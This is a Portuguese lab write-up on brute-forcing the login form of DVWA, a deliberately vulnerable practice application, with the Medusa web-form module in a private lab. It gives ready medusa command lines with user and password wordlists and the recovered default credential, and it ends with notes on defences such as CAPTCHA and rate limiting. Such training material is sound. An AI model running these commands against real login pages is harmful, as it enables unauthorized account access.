# Automação de Tentativas no Formulário de Login do DVWA

## Contexto

Diferente do FTP, atacar um formulário web exige entender **como a aplicação responde** a uma tentativa de login malsucedida, já que não existe um "protocolo padrão" como no FTP ou SMB — cada aplicação web pode estruturar sua resposta de forma diferente. O módulo `web-form` do Medusa foi criado exatamente para lidar com esse cenário.

## Identificando o formulário

Acessando `http://192.168.56.20/dvwa/login.php` e inspecionando o HTML (ou usando as ferramentas de desenvolvedor do navegador), identificam-se os campos relevantes do formulário:

```html
<input type="text" name="username">
<input type="password" name="password">
<input type="submit" name="Login" value="Login">
```

Com o nível de segurança do DVWA em `low`, não há token CSRF no formulário de login, o que simplifica a automação (em níveis mais altos, seria necessário primeiro capturar o token a cada tentativa, o que foge do escopo deste exercício).

## Identificando a mensagem de falha

Tentando um login propositalmente errado, a página retorna a mensagem:

```
Login failed
```

Essa string é o que o Medusa vai usar como critério para saber se uma tentativa falhou ou teve sucesso.

## Sintaxe do módulo web-form

O módulo `web-form` do Medusa espera um parâmetro `-m` descrevendo a URL, os campos do formulário e a string que indica falha:

```bash
medusa -h 192.168.56.20 \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```

> A sintaxe exata do parâmetro `-m` pode variar entre versões do Medusa; o essencial é informar a URL do formulário, os campos a preencher (deixando o Medusa substituir usuário e senha automaticamente nos campos correspondentes) e o texto que aparece quando o login falha.

## Executando o ataque

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 4 -f -v 6
```

Aqui, `^USER^` e `^PASS^` são os marcadores que o Medusa substitui automaticamente pelas combinações testadas.

## Resultado

Assim como no cenário de FTP, ao encontrar a credencial `admin` / `password` (padrão do DVWA), o Medusa reporta:

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
```

## Validando manualmente

A validação foi feita simplesmente logando na interface web do DVWA com a credencial encontrada e confirmando o acesso ao painel autenticado.

## Reflexão

Esse cenário deixou evidente uma diferença importante em relação a serviços como FTP e SSH: aplicações web **raramente seguem um padrão fixo de resposta**, então qualquer automação de força bruta contra um formulário precisa primeiro ser "calibrada" manualmente (entender os campos, a mensagem de erro, se existe token anti-CSRF, se existe captcha). Isso também explica por que, na prática defensiva, medidas como CAPTCHA, rate limiting por IP e bloqueio progressivo de conta são tão mais comuns em aplicações web do que em serviços de infraestrutura mais antigos — a superfície de ataque é diferente, e a defesa precisa acompanhar.
